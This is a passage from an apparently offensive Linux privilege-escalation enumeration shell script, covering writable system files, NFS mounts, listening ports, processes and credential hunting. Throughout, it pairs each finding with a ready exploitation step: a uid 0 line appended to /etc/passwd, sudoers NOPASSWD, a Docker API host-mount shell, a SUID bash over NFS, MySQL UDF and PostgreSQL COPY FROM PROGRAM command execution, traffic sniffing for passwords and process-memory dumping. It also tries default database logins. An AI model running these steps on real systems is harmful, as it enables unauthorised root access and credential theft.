grep -E '/__pycache__$|/__pycache__/[^/]+[.]pyc$' "$W/wother" "$W/wown" 2>/dev/null | cut -f2 | sed 's#/[^/]*[.]pyc$##' | sort -u | while read -r pc; do
  [ "$myuid" != 0 ] || break
  pd=${pc%/__pycache__}
  if printf '%s\n' "$SYSP" | grep -qxF "$pd" || printf '%s\n' "$SYSP" | grep -qxF "${pd%/*}"; then hi 'Python __pycache__' "you can write $pc, the bytecode cache of a python library folder: a replaced .pyc runs in every python program that imports it"
  else mid "you can write the python bytecode cache $pc (a root script that imports from $pd runs your .pyc)"; fi
done
have perl && perl -e 'print join("\n", @INC)' 2>/dev/null | while read -r d; do
  [ -d "$d" ] && [ -w "$d" ] && [ "$myuid" != 0 ] && case $d in "$HOME"/*|.) ;; *) hi 'Perl @INC hijack' "perl @INC holds $d, which you can write";; esac
done
have ruby && ruby -e 'puts $LOAD_PATH' 2>/dev/null | while read -r d; do
  [ -d "$d" ] && [ -w "$d" ] && [ "$myuid" != 0 ] && case $d in "$HOME"/*) ;; *) hi 'Ruby LOAD_PATH hijack' "ruby \$LOAD_PATH holds $d, which you can write";; esac
done
for f in /etc/php/*/*/php.ini /etc/php.ini /etc/php/*/*/conf.d/*.ini /usr/local/etc/php/php.ini; do
  [ -f "$f" ] && [ -w "$f" ] && [ "$myuid" != 0 ] && hi 'Writable php.ini' "you can write $f: auto_prepend_file=/path/x.php runs in every PHP request and script of that SAPI"
done

sec "9. Writable files and folders that are not yours"
# what writing one kind of file gives (appended to a writable route)
wuse() {
  case $1 in
    /etc/passwd) echo "add a uid 0 line: echo 'r00t:'\$(openssl passwd -1 pass)':0:0::/root:/bin/bash' >> /etc/passwd";;
    /etc/shadow) echo "replace root's hash (openssl passwd -6 pass)";;
    /etc/sudoers|/etc/sudoers.d|/etc/sudoers.d/*) echo "add: $me ALL=(ALL) NOPASSWD: ALL";;
    /etc/crontab|/etc/cron.d*|/etc/cron.*|/var/spool/cron*) echo "add a root job";;
    /etc/profile|/etc/profile.d*|/etc/bash.bashrc|*/.bashrc|*/.profile|*/.bash_profile|*/.zshrc|*/.bash_login) echo "runs at the next login of that user";;
    *.service|*.timer|*.socket|/etc/systemd/*|/etc/init.d*|/etc/rc*) echo "runs as root at the next start of the service or boot";;
    /etc/update-motd.d*) echo "runs as root at every SSH login";;
    /etc/apt/apt.conf.d*) echo "APT::Update::Pre-Invoke runs at the next apt update";;
    /etc/logrotate*) echo "a postrotate script runs as root at the next rotation";;
    /etc/ld.so*) echo "the loader takes your library folder";;
    */authorized_keys|*/.ssh) echo "add your public key, ssh in as that user";;
    /etc/sysconfig/network-scripts*) echo "NAME=x /bin/cmd in an ifcfg file runs at ifup";;
    /etc/NetworkManager/dispatcher.d*) echo "runs as root at the next network change";;
    /etc/udev/rules.d*) echo "RUN+= runs as root at a device event";;
    /etc/pam.d*) echo "pam_exec.so runs your program at login, or pam_permit.so lets anyone in";;
    /etc/modprobe.d*) echo "install <module> /path/cmd runs when the module loads";;
    /etc/fail2ban*) echo "actionban runs as root when an IP is banned (fail a login)";;
    /etc/nginx*|/etc/apache2*|/etc/httpd*) echo "load a module or run the server as root at the next reload";;
    /etc/php*) echo "auto_prepend_file runs in every request";;
    /etc/mysql*) echo "plugin_dir or init_file run as the database account";;
    /etc/supervisor*|/etc/monit*) echo "a program entry runs as root at the next reload";;
    /etc/nagios*|/etc/zabbix*|/etc/snmp*) echo "a check, UserParameter or extend line runs as the agent account";;
    /etc/openvpn*) echo "up /path/cmd runs as root when the tunnel starts";;
    /etc/exports) echo "add no_root_squash, wait for exportfs";;
    /etc/fstab) echo "a mount with your options at the next mount -a or boot";;
    /etc/hosts) echo "point a name a root job uses at your host";;
    /etc/polkit-1*) echo "a rule that returns YES for you";;
    /etc/dbus-1*) echo "an allow line for a root service";;
    /etc/sysctl*|/proc/sys/kernel/core_pattern) echo "kernel.core_pattern=|/path/cmd runs as root at the next crash";;
    /proc/sys/kernel/modprobe) echo "the kernel runs this path as root for an unknown binary format";;
    /etc/security/capability.conf) echo "give yourself cap_setuid at login (pam_cap)";;
    */.git/hooks*) echo "a hook runs as whoever runs git there";;
    /etc/xinetd*|/etc/inetd*) echo "a service line runs your program as root on connect";;
    /etc/ssh/sshd_config*) echo "PermitRootLogin, AuthorizedKeysFile or ForceCommand at the next sshd restart";;
    /etc/doas.conf) echo "permit nopass $me as root";;
    /usr/local/bin*|/usr/local/sbin*|/usr/bin*|/usr/sbin*|/bin*|/sbin*) echo "replace a program root runs";;
    /lib*|/usr/lib*|/usr/local/lib*) echo "replace a library root programs load";;
  esac
}
CRIT='^/etc/(passwd|shadow|group|gshadow|sudoers|crontab|cron[.]|anacrontab|incron|profile|bash[.]bashrc|environment|ld[.]so|pam[.]d|security|ssh/|systemd|init|rc|update-motd[.]d|apt/apt[.]conf[.]d|modprobe[.]d|logrotate|exports|fstab|hosts[.]equiv|supervisor|sysconfig/network-scripts|NetworkManager/dispatcher|udev/rules|dbus-1|polkit-1|fail2ban|postfix|skey|doas[.]conf|xinetd|inetd|logstash|monit|nagios|zabbix|snmp|openvpn|nginx|apache2|httpd|mysql|php|redis|ansible|puppet|salt|supervisord|rsyslog|ld[.]so|kernel|sysctl|sv/|service/|runit|s6|rc[0-9S][.]d)|^/(usr/)?(local/)?(s?bin|lib|lib32|lib64|libexec)(/|$)|^/root(/|$)|^/boot/|/[.]ssh(/|$)|authorized_keys$|[.](service|timer|socket|path)$|^/var/spool/cron|/[.](bashrc|bash_profile|profile|zshrc|zshenv|bash_login)$|/[.]git/hooks'
awk -F '\t' -v crit="$CRIT" '
  { p = $2; d = p; sub(/\/[^\/]*$/, "", d); if (d == "") d = "/"; n[d]++; if (!(d in first)) first[d] = $1 " " p; line[NR] = $1 " " p; dir[NR] = d; path[NR] = p }
  END { for (i = 1; i <= NR; i++) { d = dir[i]
      if (n[d] > 12) { if (!(d in done)) { done[d] = 1; print ((d "/") ~ crit ? "H" : "M") "\t" d "/: " n[d] " writable entries, first: " first[d] } }
      else print (path[i] ~ crit ? "H" : "M") "\t" line[i] } }' "$W/wother" | sort -u | while IFS="$TAB" read -r lv l; do
  wp=${l#* }; wp=${wp%%: *}; wt=$(wuse "${wp%/}")
  if [ "$lv" = H ]; then hi 'Writable system file' "writable: $l${wt:+  -> $wt}"; else mid "writable: $l"; fi
done
# files a find by mode bits misses: write access through an ACL, or a name you can guess in a folder you cannot list
if [ "$myuid" != 0 ]; then
  for f in /etc/passwd /etc/shadow /etc/group /etc/gshadow /etc/sudoers /etc/sudoers.d /etc/sudoers.d/* /etc/sudoers.d/README /etc/sudoers.d/"$me" /etc/sudoers.d/90-cloud-init-users \
           /etc/crontab /etc/cron.d /etc/cron.d/* /etc/profile /etc/profile.d /etc/profile.d/* /etc/bash.bashrc /etc/environment /etc/ld.so.conf /etc/ld.so.conf.d /etc/ld.so.preload \
           /etc/ssh/sshd_config /etc/ssh/sshd_config.d /root/.ssh /root/.ssh/authorized_keys /etc/pam.d /etc/security /etc/systemd/system /etc/init.d /etc/rc.local /etc/update-motd.d \
           /etc/logrotate.d /etc/apt/apt.conf.d /etc/hosts /etc/doas.conf /etc/exports /etc/fstab /etc/modprobe.d /etc/udev/rules.d /etc/polkit-1/rules.d /etc/dbus-1/system.d \
           /etc/xinetd.d /etc/inetd.conf /etc/sysctl.d /etc/sysctl.conf /proc/sys/kernel/core_pattern /proc/sys/kernel/modprobe /etc/security/capability.conf; do
    [ -e "$f" ] && [ -w "$f" ] || continue
    grep -qF " $f" "$W/hi" 2>/dev/null && continue
    ac=; ls -ld "$f" 2>/dev/null | awk '{print $1}' | grep -q '+$' && ac=" (through an ACL: getfacl $f)"
    hi 'Writable system file' "you can write $f$ac  -> $(wuse "$f")"
  done
  # homes of other people: a writable home takes a key or an rc file
  for d in /root /home/*; do
    [ -d "$d" ] && [ -w "$d" ] && [ ! -O "$d" ] || continue
    hi 'Writable home folder' "you can write the home $d ($(ls -ld "$d" | awk '{print $3}')): create .ssh/authorized_keys (sshd StrictModes refuses a group or world writable home: change .bashrc then)"
  done
fi
[ -w /etc/passwd ] && [ "$myuid" != 0 ] && inf "/etc/passwd: echo 'r00t:'\$(openssl passwd -1 pass)':0:0::/root:/bin/bash' >> /etc/passwd; su r00t"
awk -F '\t' '{ n = split($2, a, "/"); k = "/" a[2] (n > 2 ? "/" a[3] : "") (n > 3 ? "/" a[4] : ""); c[k]++ } END { for (k in c) print c[k] "\t" k }' "$W/wown" | sort -rn | cap 15 | while IFS="$TAB" read -r c k; do
  det "yours outside your home: $k ($c entries)"
done
for d in /root /home/*; do
  [ -d "$d" ] && [ "$d" != "$HOME" ] && [ -r "$d" ] && [ -x "$d" ] && [ "$myuid" != 0 ] && { mid "you can read the home $d:"; ls -la "$d" 2>/dev/null | cap 40 | ind; }
done
if have getfacl; then
  T 90 getfacl -Rsp /etc /opt /srv /home /root /usr/local /var/www /var/backups /bin /sbin /usr/bin /usr/sbin /var/spool /tmp 2>/dev/null | sed -n 's/^# file: //p' | cap 60 | while read -r f; do
    ae=$(getfacl -cp "$f" 2>/dev/null | grep -E '^(user|group):[^:]+:' | tr '\n' ' ')
    if [ -w "$f" ] && [ "$myuid" != 0 ] && printf '%s\n' "$f" | grep -qE "$CRIT"; then grep -qF " $f" "$W/hi" || hi 'Writable system file' "an ACL lets you write $f: $ae  -> $(wuse "$f")"
    elif [ -w "$f" ] && [ ! -O "$f" ]; then mid "an ACL lets you write $f: $ae"
    else det "extended ACL on $f: $ae"; fi
  done
fi
LRV=$(logrotate --version 2>&1 | awk 'NR == 1 {print $2}')
# each rule block: its paths, and whether it has su (rotate as that user) and create
LRI=$(sed -n 's/^[[:space:]]*include[[:space:]]\{1,\}//p' /etc/logrotate.conf 2>/dev/null | tr '\n' ' ')
for f in /etc/logrotate.conf /etc/logrotate.d/* $(for i in $LRI; do [ -d "$i" ] && printf '%s/* ' "$i" || printf '%s ' "$i"; done); do [ -f "$f" ] && [ -r "$f" ] && cat "$f"; done 2>/dev/null |
  awk '/^[[:space:]]*#/ {next} /\{/ { p = $0; sub(/\{.*/, "", p); paths = p; su = 0; cr = 0; inb = 1; next }
       inb && /^[[:space:]]*su[[:space:]]/ { su = 1 } inb && /^[[:space:]]*create/ { cr = 1 }
       inb && /\}/ { n = split(paths, a, /[[:space:]]+/); for (i = 1; i <= n; i++) if (a[i] ~ /^\//) print a[i] "\t" su "\t" cr; inb = 0 }' | sort -u |
  while IFS="$TAB" read -r p su cr; do
  d=${p%/*}; [ "$myuid" != 0 ] && [ -d "$d" ] && [ -w "$d" ] || continue
  dm=$(ls -ldn "$d" 2>/dev/null | awk '{print $1, $3}'); gw=0; case ${dm%% *} in ?????w*|????????w*) gw=1;; esac
  rng=0; [ -n "$LRV" ] && vin "$LRV" 3.8.6 3.18.1 && rng=1
  if [ "$su" = 1 ]; then mid "logrotate ${LRV:-?} rotates $p, you can write $d, but the rule has su: it rotates as that user"
  elif [ "$gw" = 0 ] || [ "$rng" = 1 ]; then hi 'logrotate race' "logrotate ${LRV:-?} rotates $p as root and you can write $d: logrotten race (symlink $d to /etc/bash_completion.d, a .so in the log name)$([ "$cr" = 1 ] && printf ', the rule has create')"
  else mid "logrotate ${LRV:-?} rotates $p and $d is writable by others: newer logrotate refuses such a folder without su, confirm the rule (create, olddir, su)"; fi
done
# a file under /etc, a unit or a boot script that root does not own: its owner can change what root reads or runs. The config folder
# of a service that the service account owns (its name is in the path) is the normal case and is left out
if [ "$myuid" != 0 ]; then
  T 30 find /etc /usr/lib/systemd/system /lib/systemd/system /usr/local/lib/systemd/system ! -user 0 ! -user "$myuid" ! -type l -exec ls -ld {} + 2>/dev/null > "$W/nr"
  tops "$W/nr" | awk -F '\t' '{ o = tolower($1); gsub(/[^a-z0-9]/, "", o); o = substr(o, 1, 5); if (length(o) > 2 && index(tolower($2), o)) next; print }' | cap 30 > "$W/nr2"
  if [ -s "$W/nr2" ]; then
    mid "$(( $(wc -l < "$W/nr2") )) entries under /etc or in a unit folder belong to an account that is not root: that account can change what root reads or runs (take it first):"
    cut -f2 "$W/nr2" | while read -r p; do ls -ld "$p" 2>/dev/null; done | rows 8
  fi
fi

sec "10. Mounts, NFS, disks"
if [ -r /etc/exports ]; then
  grep -vE '^[[:space:]]*(#|$)' /etc/exports | while read -r l; do
    case $l in *no_root_squash*) hi 'NFS no_root_squash' "NFS export with no_root_squash: $l  -> mount it from Kali as root and drop a SUID bash";;
      *no_all_squash*|*insecure*) mid "NFS export: $l  -> a matching uid on Kali reads and writes it";; *) mid "NFS export: $l";; esac
  done
fi
for m in $NETFS; do mid "network mount $m is not walked: look inside by hand ($(awk -v m="$m" '$2 == m {print $1, $3, $4}' /proc/mounts | cut -c1-120))"; done
# O7: an NFS mount without nosuid lets a SUID file you plant (via a no_root_squash export) run as root here
awk '$3 ~ /^nfs/ && $4 !~ /nosuid/ {print $2}' /proc/mounts 2>/dev/null | while read -r m; do mid "NFS mount $m allows SUID (no nosuid): a SUID root binary placed through the export runs as root here"; done
# a device mount option that lets you remount it (user/users/owner)
grep -vE '^[[:space:]]*(#|$)' /etc/fstab 2>/dev/null | awk '$4 ~ /(^|,)(user|users|owner)(,|$)/ {print $1, $2, $4}' | while read -r l; do mid "fstab mount with a user option: $l (you may mount it: mount $l may expose files)"; done
grep -vE '^[[:space:]]*(#|$)' /etc/fstab 2>/dev/null | grep -iE 'credentials=|password=|pass=|username=' | while read -r l; do
  hi 'Credentials in /etc/fstab' "credentials in /etc/fstab: $l"; cf=$(printf '%s' "$l" | sed -n 's/.*credentials=\([^, ]*\).*/\1/p'); [ -n "$cf" ] && [ -r "$cf" ] && cat "$cf" | ind
done
for dv in /dev/sd? /dev/sd?[0-9] /dev/vd? /dev/vd?[0-9] /dev/xvd? /dev/xvd?[0-9] /dev/nvme?n? /dev/nvme?n?p? /dev/dm-* /dev/mapper/* /dev/mem /dev/kmem; do
  [ -e "$dv" ] && [ ! -d "$dv" ] && [ -r "$dv" ] && [ "$myuid" != 0 ] && hi 'Readable raw device' "you can read the raw device $dv: debugfs $dv, or strings on it"
done
have lsblk && lsblk -rno NAME,SIZE,FSTYPE,MOUNTPOINT 2>/dev/null | awk '$3 != "" && $3 != "swap" && $4 == "" {print}' | while read -r l; do mid "filesystem that is not mounted: $l"; done
awk '$2 ~ /^\/(mnt|media|srv|backup|data|opt)\// || $2 ~ /^\/(mnt|backup|data)$/ {print $1, $2, $3}' /proc/mounts 2>/dev/null | while read -r l; do inf "extra mount: $l"; done

hprobe() {   # hprobe HOST PORT: the page title, else the first text line, of a web port
  case $1 in *:*) hu="[$1]";; *) hu=$1;; esac; r=
  if have curl; then r=$(T 6 curl -sk -m 4 "http://$hu:$2/" 2>/dev/null | head -c 4000 | tr -d '\000')
  elif have wget; then r=$(T 6 wget -qO- -T 4 "http://$hu:$2/" 2>/dev/null | head -c 4000 | tr -d '\000'); fi
  [ -n "$r" ] || return 0
  t=$(printf '%s' "$r" | tr '\r\n' '  ' | sed -n 's/.*<[Tt][Ii][Tt][Ll][Ee][^>]*>\([^<]*\)<.*/\1/p')
  [ -n "$t" ] || t=$(printf '%s\n' "$r" | sed 's/<[^>]*>//g' | LC_ALL=C tr -cd '[:print:]\n' | awk '/[[:alnum:]]/ {print; exit}')
  printf '%s' "$t" | sed 's/^ *//' | cut -c1-80
}
sec "11. Listening ports"
if have ss; then LS=$(ss -tulpn 2>/dev/null | awk 'NR > 1 {print $1, $5, $7}')
elif have netstat; then LS=$(netstat -tulpn 2>/dev/null | awk '$1 ~ /^(tcp|udp)/ {print $1, $4, $NF}')
else LS=; mid "no ss and no netstat here: listeners are the lines with state 0A in /proc/net/tcp (hex address:port)"; fi
: > "$W/lsn"
printf '%s\n' "$LS" | sort -u | awk '
  BEGIN { split("21 ftp,22 ssh,23 telnet,25 smtp,53 dns,80 http,110 pop3,111 rpcbind,139 smb,143 imap,389 ldap,443 https,445 smb,631 cups,873 rsync,1433 mssql,1521 oracle,2049 nfs,2375 docker api,2376 docker api,3000 web app,3306 mysql,4369 erlang epmd,4505 salt,4506 salt,4555 james admin,5000 web app,5432 postgres,5555 adb,5601 kibana,5900 vnc,5901 vnc,5984 couchdb,5985 winrm,6379 redis,7687 neo4j,8000 web app,8021 freeswitch event socket,8080 web app,8082 h2 console,8089 splunk,8443 web app,8500 consul,8888 web app,9000 php-fpm or web,9001 supervisor,9090 web app,9200 elasticsearch,9229 node inspector,9600 logstash,10000 webmin,10250 kubelet,11211 memcached,25151 cobbler,27017 mongodb", a, ","); for (i in a) { split(a[i], b, " "); n[b[1]] = substr(a[i], length(b[1]) + 2) } }
  NF { addr = $2; port = addr; sub(/.*:/, "", port); host = addr; sub(/:[^:]*$/, "", host); name = (port in n) ? " (" n[port] ")" : ""
       loc = (host ~ /^127[.]/ || host == "[::1]" || host == "::1" || host ~ /^\[::ffff:127/)
       print ((port == 2375 || port == 2376) ? "H" : loc ? "M" : "I") "\t" $1 " " addr name "  " $3 }' | while IFS="$TAB" read -r lv l; do
  if [ "$lv" = H ]; then hi 'Docker API port' "Docker API port open: $l  -> docker -H tcp://<that address> run -v /:/mnt --rm -it <image> chroot /mnt sh"
  elif [ "$lv" = M ]; then
    # a local web port: its page title says which app runs there (a root app behind the firewall is a common route)
    set -- $l; hp=${2##*:}; hh=${2%:*}; hh=${hh%%%*}; hh=${hh#[}; hh=${hh%]}; ht=
    case $1:$hp in tcp:53) ;; tcp:*) ht=$(hprobe "$hh" "$hp");; esac
    mid "local only: $l  -> forward it (ssh -L, chisel) and look at it from Kali${ht:+  (HTTP answers: $ht)}"; else det "listening: $l"; printf '%s\n' "$l" >> "$W/lsn"; fi
done
[ -s "$W/lsn" ] && inf "listening on the network: $(awk '{ p = $2; sub(/.*:/, "", p); n = ""; if ($3 ~ /^[(]/) { n = " " $3; if ($3 !~ /[)]$/) n = n " " $4 }; k = $1 " " p n; if (!(k in s)) { s[k] = 1; o = o (o == "" ? "" : ", ") k } } END { print o }' "$W/lsn")  (a port your scan did not show is behind the firewall: forward it)"
# saved firewall rules that you can read: a port that listens and is not let in from outside is reached through a forward
for f in /etc/iptables/rules.v4 /etc/iptables/rules.v6 /etc/sysconfig/iptables /etc/sysconfig/ip6tables /etc/iptables.rules /etc/nftables.conf /etc/ufw/user.rules /etc/firewalld/zones/*.xml; do
  [ -s "$f" ] && [ -r "$f" ] || continue
  fp=$(grep -vE '^[[:space:]]*#' "$f" 2>/dev/null | grep -oE '(--dports?|dport|port=")[ ]*[{]?[0-9][0-9:, -]*' | grep -oE '[0-9][0-9:, -]*' | tr -d ' ' | tr ',' '\n' | sort -un | cap 30 | tr '\n' ' ')
  if [ -n "$fp" ]; then inf "firewall rules you can read ($f) name the ports: ${fp% }  (a listening port that is not among them is reached with a forward: ssh -L, chisel)"
  else det "firewall rules file you can read, no port rule in it: $f"; fi
done
# L4: can you capture traffic here (cleartext logins on loopback and the LAN)
if [ "$myuid" != 0 ]; then
  if have tcpdump && T 3 tcpdump -D >/dev/null 2>&1 && T 3 tcpdump -c1 -i lo >/dev/null 2>&1; then hi 'Traffic capture' "you can capture traffic: tcpdump -i any -A -s0 | grep -iE 'authorization|cookie|pass|token' (a local service may send cleartext logins)"
  elif have dumpcap && getcap "$(command -v dumpcap 2>/dev/null)" 2>/dev/null | grep -q cap_net_raw; then hi 'Traffic capture' "dumpcap carries cap_net_raw: dumpcap -i any -w /tmp/c.pcap, then read it for cleartext logins"; fi
fi

sec "12. Processes"
PSC='ps -eo user:32,pid,ppid,args'; $PSC >/dev/null 2>&1 || PSC='ps -eo user,pid,ppid,args'; $PSC >/dev/null 2>&1 || PSC='ps -o user,pid,ppid,args'
$PSC 2>/dev/null | awk 'NR > 1 && $4 !~ /^\[/' > "$W/ps"
[ "$(awk -v me="$me" '$1 != me' "$W/ps" | wc -l)" -lt 3 ] && inf "you see almost only your own processes (hidepid or a container)"
awk -v me="$me" '$1 != me { u = $1; $1 = $2 = $3 = ""; sub(/^ +/, ""); print u "\t" $0 }' "$W/ps" | sort -u > "$W/psx"
# PDIR: a path that starts in a folder where people put their own programs (not /var/run/lightdm/root/:0).
# PINT: an interpreter that runs a script.
PDIR='(^|[^A-Za-z0-9_./-])/(opt|home|srv|tmp|var/www|var/tmp|dev/shm|usr/local|root|mnt|data|app|backup)(/| |$)'
PINT='(^|[/ ])(python[0-9.]*|perl|ruby|node|php[0-9.]*|bash|sh|java) +[^-]'
grep -E "$PDIR|$PINT" "$W/psx" | while IFS="$TAB" read -r u a; do
  if ! printf '%s\n' "$a" | grep -qE "$PDIR"; then
    # the interpreter runs a script that a package owns and that you cannot write: a normal service
    s=$(printf '%s\n' "$a" | awk '{ for (i = 1; i < NF; i++) if ($i ~ /(^|\/)(python[0-9.]*|perl|ruby|node|php[0-9.]*|bash|sh|java)$/ && $(i + 1) !~ /^-/) { print $(i + 1); exit } }')
    case $s in /*) owned "$s" && [ ! -w "$s" ] && continue;; esac
  fi
  mid "process of $u: $(printf '%s' "$a" | cut -c1-200)"
  pin "$a" "process of $u"
done
grep -E 'jdwp|-Xdebug|--inspect|--remote-debugging-port|gdbserver' "$W/psx" | while IFS="$TAB" read -r u a; do hi 'Debug port' "debug port open in a process of $u: $(printf '%s' "$a" | cut -c1-200)"; done
# an Xvfb started with -fbdir keeps the screen of that display in a file: readable = you see what the other account types
grep -E '(^|[[:space:]/])Xvfb( |$).*-fbdir' "$W/psx" | while IFS="$TAB" read -r u a; do
  [ "$u" = "$me" ] && continue
  d=$(printf '%s\n' "$a" | sed -n 's/.*-fbdir[ =]*\([^ ]*\).*/\1/p')
  for x in "$d"/Xvfb_screen*; do [ -r "$x" ] && hi 'Xvfb screen file' "the screen of $u is a file you can read: $x (cp it to /tmp/s.xwd, then xwud -in /tmp/s.xwd or convert xwd:/tmp/s.xwd s.png; repeat while they type)"; done
done
# snmpd with a read-write community: a write to NET-SNMP-EXTEND-MIB makes snmpd run a program
for snf in /etc/snmp/snmpd.conf /etc/snmp/snmpd.conf.d/*.conf; do
  [ -r "$snf" ] || continue
  snrw=$(grep -E '^[[:space:]]*(rwcommunity6?|rwuser)[[:space:]]' "$snf" 2>/dev/null | head -1 | sed 's/^[[:space:]]*//')
  [ -n "$snrw" ] && hi 'SNMP write community' "$snf holds a read-write community ($snrw): snmpset creates an nsExtend entry and snmpd runs it, as $(awk -F '\t' '$2 ~ /(^|\/)snmpd( |$)/ { print $1; f = 1; exit } END { if (!f) print "the snmpd account" }' "$W/psx")"
done
while IFS="$TAB" read -r u a; do csec "$u" "$a"; done < "$W/psx"
awk -F '\t' '$1 == "root" && $2 ~ /(mysqld|mariadbd)( |$)/' "$W/psx" | cap 1 | while read -r l; do hi 'MySQL as root' "MySQL or MariaDB runs as root: with DB root access a UDF (lib_mysqludf_sys) gives a root shell"; done
awk -F '\t' '$1 == "root" && $2 ~ /redis-server/' "$W/psx" | cap 1 | while read -r l; do mid "redis runs as root: CONFIG SET dir and dbfilename write a cron or authorized_keys"; done
have redis-cli && [ "$(T 5 redis-cli ping 2>/dev/null </dev/null)" = PONG ] && mid "redis answers without a password: redis-cli"
# the database logins that LinEnum-ng and linPEAS try in a plain run: the admin account without a password, then with the vendor default.
# Each login runs select 1 and nothing else; what the access gives is yours to use. A password that the script found is not tried here.
# A trust line in a readable pg_hba.conf says the same without a login
runs() { awk -F '\t' -v r="$1" '$2 ~ r { f = 1 } END { exit !f }' "$W/psx" 2>/dev/null; }
if [ "$myuid" != 0 ]; then
  if [ -S /run/mysqld/mysqld.sock ] || [ -S /var/run/mysqld/mysqld.sock ] || [ -S /var/lib/mysql/mysql.sock ] || [ -S /tmp/mysql.sock ] || runs '(mysqld|mariadbd)( |$)'; then
    myc=; for c in mysql mariadb; do have "$c" && { myc=$c; break; }; done
    if [ -z "$myc" ]; then mid "MySQL or MariaDB runs here and this host has no mysql client: forward port 3306 and test root without a password and root / root from Kali"
    elif T 5 "$myc" -u root -e 'select 1' >/dev/null 2>&1 </dev/null; then hi 'MySQL as root' "$myc -u root works without a password: DB root (read mysql.user, read and write files, a UDF when the server runs as root)"
    elif T 5 "$myc" -u root -proot -e 'select 1' >/dev/null 2>&1 </dev/null; then hi 'MySQL as root' "$myc -u root -proot works (the default password root): DB root (read mysql.user, read and write files, a UDF when the server runs as root)"
    else mid "MySQL or MariaDB runs here; root without a password and root / root are refused. A password from a config file of the web app is the next try: $myc -u <user> -p"; fi
  fi
  pgt=$(grep -lsE '^[[:space:]]*(local|host)[[:space:]]+all[[:space:]]+(all|postgres)[[:space:]].*trust' /etc/postgresql/*/*/pg_hba.conf /var/lib/pgsql/data/pg_hba.conf /var/lib/pgsql/*/data/pg_hba.conf /var/lib/postgresql/data/pg_hba.conf 2>/dev/null | head -1)
  if [ -n "$pgt" ]; then hi 'PostgreSQL without a password' "$pgt holds a trust line for postgres: psql -U postgres works without a password, COPY ... FROM PROGRAM runs commands"
  elif [ -S /run/postgresql/.s.PGSQL.5432 ] || [ -S /var/run/postgresql/.s.PGSQL.5432 ] || [ -S /tmp/.s.PGSQL.5432 ] || runs '(^|/)(postgres|postmaster)( |:|$)'; then
    if ! have psql; then mid "PostgreSQL runs here and this host has no psql client: forward port 5432 and test postgres without a password and postgres / postgres from Kali"
    elif T 5 psql -U postgres -w -c 'select 1' >/dev/null 2>&1 </dev/null; then hi 'PostgreSQL without a password' "psql -U postgres works without a password: COPY ... FROM PROGRAM runs commands as the database account"
    elif PGPASSWORD=postgres T 5 psql -h 127.0.0.1 -U postgres -w -c 'select 1' >/dev/null 2>&1 </dev/null; then hi 'PostgreSQL without a password' "psql -h 127.0.0.1 -U postgres works with the default password postgres: COPY ... FROM PROGRAM runs commands as the database account"
    else mid "PostgreSQL runs here; postgres without a password and postgres / postgres are refused. A password from a config file of the web app is the next try: psql -h 127.0.0.1 -U <user> -d <database>"; fi
  fi
fi
# K2/K4: the program file and working folder of each process of another account
for p in /proc/[0-9]*; do
  [ -r "$p/status" ] || continue
  pu=$(awk '/^Uid:/ {print $2}' "$p/status" 2>/dev/null); [ -n "$pu" ] && [ "$pu" != "$myuid" ] || continue
  pid=${p#/proc/}
  ex=$(readlink "$p/exe" 2>/dev/null)
  case $ex in
    *'(deleted)') mid "process $pid of uid $pu runs a deleted binary (${ex% (deleted)}): read it back with cp /proc/$pid/exe /tmp/x, or /proc/$pid/maps";;
    /*) [ -w "$ex" ] && [ "$myuid" != 0 ] && hi 'Writable program run by root' "process $pid of uid $pu runs $ex, which you can write: replace it, wait for a restart";;
  esac
  cw=$(readlink "$p/cwd" 2>/dev/null)
  case $cw in /*) [ -w "$cw" ] && [ "$myuid" != 0 ] && [ ! -k "$cw" ] && mid "process $pid of uid $pu works in $cw, which you can write: a relative script or library it loads is yours to plant";; esac
  # K5: another account's /proc/PID/mem readable means its memory (and secrets in it) is yours
  [ -r "$p/mem" ] && [ "$myuid" != 0 ] && { grep -q . "$p/maps" 2>/dev/null && hi 'Readable process memory' "you can read the memory of process $pid (uid $pu): dump it (dd if=/proc/$pid/mem) and grep for passwords"; }
done 2>/dev/null
# K3: a su or sudo child of a person's shell means that person authenticates nearby (take their session, rc files)
awk -F '\t' '$2 ~ /^(su|sudo)( |$)/ {print $1 "\t" $2}' "$W/psx" | awk '!s[$0]++' | while IFS="$TAB" read -r u a; do mid "a process of $u runs $(printf '%s' "$a" | cut -c1-60): that account uses su/sudo here, its session and rc files are worth taking"; done
# K5: your own processes worth dumping for keys, when ptrace is allowed
PTS=$(cat /proc/sys/kernel/yama/ptrace_scope 2>/dev/null)
if [ "${PTS:-0}" -le 1 ] 2>/dev/null && [ "$myuid" != 0 ]; then
  $PSC 2>/dev/null | awk -v me="$me" 'NR > 1 && $1 == me && $4 ~ /(ssh-agent|gpg-agent|gnome-keyring|keepassxc|mysql$|mysql | psql|vault server|sshpass)/ {print $2 "\t" $4}' | awk '!s[$0]++' | cap 5 | while IFS="$TAB" read -r pid a; do
    mid "your process $pid ($(printf '%s' "$a" | cut -c1-50)) may hold keys in memory: gdb -p $pid, or dump /proc/$pid/mem (ptrace_scope=$PTS)"
  done
fi

sec "13. Credentials and loot"
SQ="'"
KEYRX='^-----BEGIN ([A-Z0-9]+ )*PRIVATE KEY( BLOCK)?-----'
# Not loot: the inner files of a browser profile (the login files stay), login records, backups that a desktop
# program keeps of its own settings, empty files, your own X cookie, and a .db file that is not SQLite.
awk -F '\t' '
  { p = $2; b = p; sub(/.*\//, "", b) }
  p ~ /\/([.]mozilla|[.]thunderbird|snap\/firefox|[.]config\/(chromium|google-chrome[^\/]*|BraveSoftware|microsoft-edge[^\/]*|vivaldi|opera))\// && b !~ /^(logins[.]json|key[34][.]db|cookies[.]sqlite|places[.]sqlite)$|[.]kdbx?$/ { next }
  p ~ /\/[.]pki\/nssdb\/|^\/var\/log\/(wtmp|lastlog2?)[.]db$|^\/var\/lib\/(wtmpdb|lastlog)\// { next }
  p ~ /\/[.](config|cache|local\/share)\// && p !~ /\/Trash\// && b ~ /[.](bak|backup|old|orig|save|swp)$/ && tolower(b) !~ /pass|cred|secret|key|login|token|sitemanager|rclone|filezilla|remmina|vault|wallet/ { next }
  { print }' "$W/names" > "$W/names1"
: > "$W/names2"; ndb=0
while IFS="$TAB" read -r r p; do
  case $p in
    */.Xauthority|*/.ICEauthority) [ -O "$p" ] && continue;;
    *.bak|*.backup|*.old|*.orig|*.save|*.swp|*.zip|*.7z|*.rar|*.tar|*.tgz|*.gz|*.bz2|*.sql|*.sqlite|*.sqlite3|*.db|*.mdb|*.pcap|*.pcapng|*.cap|*.doc|*.docx|*.xls|*.xlsx|*.ppt|*.pptx|*.odt|*.ods|*.pdf|*.csv)
